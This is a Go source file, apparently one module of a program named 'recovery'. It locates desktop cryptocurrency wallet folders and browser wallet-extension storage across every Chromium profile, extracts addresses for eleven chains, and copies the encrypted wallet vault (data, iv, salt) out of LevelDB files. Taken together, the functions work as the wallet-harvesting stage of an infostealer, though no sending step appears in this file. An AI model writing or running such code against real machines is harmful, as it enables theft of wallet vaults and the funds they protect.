package scanner

import (
	"bufio"
	"fmt"
	"os"
	"path/filepath"
	"regexp"
	"strings"

	"recovery/recovery/browser"
	"recovery/recovery/types"
)

type walletConfig struct {
	Name    string
	SubPath string
	Base    string
	SubSubPath string
}

var ethAddrRe  = regexp.MustCompile(`0x[0-9a-fA-F]{40}`)
var btcAddrRe  = regexp.MustCompile(`\b(?:[13][a-km-zA-HJ-NP-Z1-9]{25,34}|bc1[ac-hj-np-z02-9]{11,71})\b`)
var ltcAddrRe  = regexp.MustCompile(`\b(?:[LM3][a-km-zA-HJ-NP-Z1-9]{25,34}|ltc1[ac-hj-np-z02-9]{11,71})\b`)
var xrpAddrRe  = regexp.MustCompile(`\br[1-9A-HJ-NP-Za-km-z]{24,34}\b`)
var solAddrRe  = regexp.MustCompile(`\b[1-9A-HJ-NP-Za-km-z]{32,44}\b`)
var tronAddrRe = regexp.MustCompile(`\bT[1-9A-HJ-NP-Za-km-z]{33}\b`)
var dogeAddrRe = regexp.MustCompile(`\bD[5-9A-HJ-NP-U][1-9A-HJ-NP-Za-km-z]{24,33}\b`)
var adaAddrRe  = regexp.MustCompile(`\baddr1[0-9a-z]{20,100}\b`)
var dotAddrRe  = regexp.MustCompile(`\b[1-9A-HJ-NP-Za-km-z]{47,48}\b`)
var cosmosAddrRe = regexp.MustCompile(`\bcosmos1[ac-hj-np-z02-9]{38,58}\b`)
var dashAddrRe = regexp.MustCompile(`\bX[1-9A-HJ-NP-Za-km-z]{24,34}\b`)

var vaultRe = regexp.MustCompile(`\{"data":"[A-Za-z0-9+/=]+","iv":"[A-Za-z0-9+/=]+","salt":"[A-Za-z0-9+/=]+(?:","lib":"[^"]*")?\}`)

const maxFileReadSize = 10 * 1024 * 1024
const maxAddresses = 50

var allPatterns = []*regexp.Regexp{
	ethAddrRe,
	btcAddrRe,
	ltcAddrRe,
	xrpAddrRe,
	solAddrRe,
	tronAddrRe,
	dogeAddrRe,
	adaAddrRe,
	dotAddrRe,
	cosmosAddrRe,
	dashAddrRe,
}

func ScanWallets() []types.WalletResult {
	var results []types.WalletResult
	results = append(results, scanDesktopWallets()...)
	results = append(results, scanBrowserWalletData()...)
	return results
}

func scanDesktopWallets() []types.WalletResult {
	var results []types.WalletResult
	for _, w := range getDesktopWalletPaths() {
		base := resolveWalletBase(w.Base)
		if base == "" {
			continue
		}
		dir := filepath.Join(base, w.SubPath)
		info, err := os.Stat(dir)
		if err != nil || !info.IsDir() {
			continue
		}
		files, totalSize := countDirContents(dir)
		if files == 0 {
			continue
		}
		wr := types.WalletResult{
			Name:  w.Name,
			Type:  "desktop",
			Path:  dir,
			Files: files,
			Size:  totalSize,
		}
		addressDir := dir
		if w.SubSubPath != "" {
			addressDir = filepath.Join(filepath.Dir(dir), w.SubSubPath)
		}
		wr.Addresses = extractAddressesFromDir(addressDir)
		results = append(results, wr)
	}
	return results
}

func scanBrowserWalletData() []types.WalletResult {
	var results []types.WalletResult
	for _, cfg := range browser.Browsers {
		if cfg.IsFirefox {
			continue
		}
		profiles := browser.FindProfileDirs(cfg)
		for _, profile := range profiles {
			lesDir := filepath.Join(profile.Path, "Local Extension Settings")
			for extID, walletName := range knownWalletExtensions {
				extDataDir := filepath.Join(lesDir, extID)
				info, err := os.Stat(extDataDir)
				if err != nil || !info.IsDir() {
					continue
				}
				files, totalSize := countDirContents(extDataDir)
				if files == 0 {
					continue
				}
				wr := types.WalletResult{
					Name:  fmt.Sprintf("%s (%s/%s)", walletName, cfg.Name, profile.Name),
					Type:  "extension",
					Path:  extDataDir,
					Files: files,
					Size:  totalSize,
				}
				wr.Addresses = extractAddressesFromDir(extDataDir)
				wr.VaultData = extractVaultData(extDataDir)
				results = append(results, wr)
			}
		}
	}
	return results
}

func extractAddressesFromDir(dir string) []string {
	seen := make(map[string]bool)
	var addrs []string

	filepath.Walk(dir, func(path string, info os.FileInfo, err error) error {
		if err != nil || info.IsDir() || info.Size() == 0 || info.Size() > maxFileReadSize {
			return nil
		}
		if len(addrs) >= maxAddresses {
			return filepath.SkipAll
		}

		f, err := os.Open(path)
		if err != nil {
			return nil
		}
		defer f.Close()

		scanner := bufio.NewScanner(f)
		scanner.Buffer(make([]byte, 256*1024), 256*1024)
		for scanner.Scan() {
		line := scanner.Text()

		for _, re := range allPatterns {
			indices := re.FindAllStringIndex(line, maxAddresses-len(addrs))

			for _, loc := range indices {
				m := line[loc[0]:loc[1]]
				addr := strings.ToLower(m)

				if !seen[addr] {
					seen[addr] = true
					addrs = append(addrs, m)

					if len(addrs) >= maxAddresses {
						return filepath.SkipAll
					}
				}
			}
		}
	}
		return nil
	})
	return addrs
}

func extractVaultData(dir string) string {
	var vault string
	filepath.Walk(dir, func(path string, info os.FileInfo, err error) error {
		if err != nil || info.IsDir() || vault != "" {
			return nil
		}
		ext := strings.ToLower(filepath.Ext(path))
		if ext != ".ldb" && ext != ".log" {
			return nil
		}
		if info.Size() == 0 || info.Size() > maxFileReadSize {
			return nil
		}
		data, err := os.ReadFile(path)
		if err != nil {
			return nil
		}
		match := vaultRe.Find(data)
		if match != nil {
			vault = string(match)
			return filepath.SkipAll
		}
		return nil
	})
	return vault
}

func countDirContents(dir string) (int, int64) {
	var count int
	var totalSize int64
	filepath.Walk(dir, func(_ string, info os.FileInfo, err error) error {
		if err != nil || info.IsDir() {
			return nil
		}
		count++
		totalSize += info.Size()
		return nil
	})
	return count, totalSize
}